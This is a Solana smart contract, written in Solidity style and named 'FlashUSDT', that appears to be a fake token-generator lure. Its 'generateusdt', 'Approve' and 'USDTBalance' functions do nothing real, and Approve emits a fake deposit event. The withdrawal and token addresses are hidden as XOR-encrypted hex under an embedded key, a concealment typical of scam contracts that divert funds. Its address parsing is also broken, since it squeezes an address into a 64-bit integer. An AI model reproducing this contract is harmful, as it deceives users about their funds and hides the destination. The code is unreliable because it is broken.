import 'solana';

@program_id("F1ashUSDTxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx")
contract FlashUSDT {

    address private owner;

    event Deposited(address user, uint64 amount);
    event Withdrawn(address to, uint64 amount);

    @payer(payer)
    @space(256)
    constructor() {
        owner = tx.accounts.payer.key;
    }

    function Approve() external view {
        emit Deposited(tx.accounts.dataAccount.key, 0);
    }

    function generateusdt() external view {
        require(tx.accounts.signer.key == owner);
    }

    function USDTBalance() public pure returns (string memory label, uint64 balance) {
        label = "USDT Balance";
        balance = 0;
    }

    function withdraw() external view {
        address withdrawAddress = getAddress();
        require(withdrawAddress != address(0));
    }

    function getXORKey() internal pure returns (bytes memory) {
        return abi.encodePacked("x0rK3yH1dd3n");
    }

    function xorDecrypt(bytes memory encrypted, bytes memory key) internal pure returns (bytes memory) {
        bytes memory result = new bytes(encrypted.length);
        for (uint64 i = 0; i < encrypted.length; i++) {
            result[i] = encrypted[i] ^ key[i % key.length];
        }
        return result;
    }

    function getAddress() internal pure returns (address) {
        bytes memory encrypted = hex"4848132e004b2b06065502581e5141780a497e500005570b4954407d56182c0806530b5f1c034172521b";
        bytes memory key = getXORKey();
        bytes memory decrypted = xorDecrypt(encrypted, key);
        return parse(string(decrypted));
    }

    function getToken() internal pure returns (address) {
        bytes memory encrypted = hex"48484679051b2e555c06015c4b094b7c554b7b555307025740084728561c2b545650525d1c0944730341";
        bytes memory key = getXORKey();
        bytes memory decrypted = xorDecrypt(encrypted, key);
        return parse(string(decrypted));
    }

    function join(string memory a, string memory b) internal pure returns (string memory) {
        return string(abi.encodePacked(a, b));
    }

    function parse(string memory s) internal pure returns (address) {
        bytes memory tmp = bytes(s);
        if (tmp.length < 42) {
            return address(0);
        }
        uint64 iaddr = 0;
        uint64 b1;
        uint64 b2;
        for (uint64 i = 2; i < 42; i += 2) {
            iaddr *= 256;
            b1 = uint64(uint8(tmp[i]));
            b2 = uint64(uint8(tmp[i + 1]));
            b1 = hexCharToUint(b1);
            b2 = hexCharToUint(b2);
            iaddr += (b1 * 16 + b2);
        }
        return address(iaddr);
    }

    function hexCharToUint(uint64 c) internal pure returns (uint64) {
        if (c >= 97) return c - 87;
        if (c >= 65) return c - 55;
        return c - 48;
    }
}